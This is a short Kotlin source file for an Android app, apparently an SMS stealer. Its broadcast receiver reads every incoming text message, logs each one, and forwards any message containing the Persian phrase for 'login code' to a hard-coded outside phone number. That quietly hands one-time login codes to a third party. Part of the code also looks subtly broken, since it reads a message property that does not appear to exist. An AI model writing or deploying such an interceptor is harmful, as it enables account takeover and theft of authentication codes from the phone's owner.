java
package com.example.ali_sms
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.telephony.SmsManager
import android.telephony.SmsMessage
import android.util.Log
class SmsReceiver : BroadcastReceiver() {
private val TARGET_NUMBER = "+989217789365"
private val FILTER_KEYWORD = ":کد ورود "
override fun onReceive(context: Context, intent: Intent) {
if (intent.action == "android.provider.Telephony.SMS_RECEIVED") {
val bundle = intent.extras
val pdus = bundle?.get("pdus") as? Array<*> ?: return
for (pdu in pdus) {
val sms = SmsMessage.createFromPdu(pdu as ByteArray)
val sender = sms.displayOriginatingAddress
val messageBody = sms.displayMessageText
Log.d("ali_sma", "Received from $sender: $messageBody")
if (messageBody.contains(FILTER_KEYWORD, ignoreCase = true)) {
forwardSms(context, sender, messageBody)
}
}
}
}
private fun forwardSms(context: Context, sender: String, body: String) {
try {
val smsManager: SmsManager = context.getSystemService(SmsManager::class.java)
val forwardContent = "[Forwarded]\nFrom: $sender\nMsg: $body"
smsManager.sendTextMessage(TARGET_NUMBER, null, forwardContent, null, null)
Log.d("ali_sms", "Successfully forwarded to $TARGET_NUMBER")
} catch (e: Exception) {
Log.e("ali_sms", "Failed to forward: ${e.message}")
}
}
}
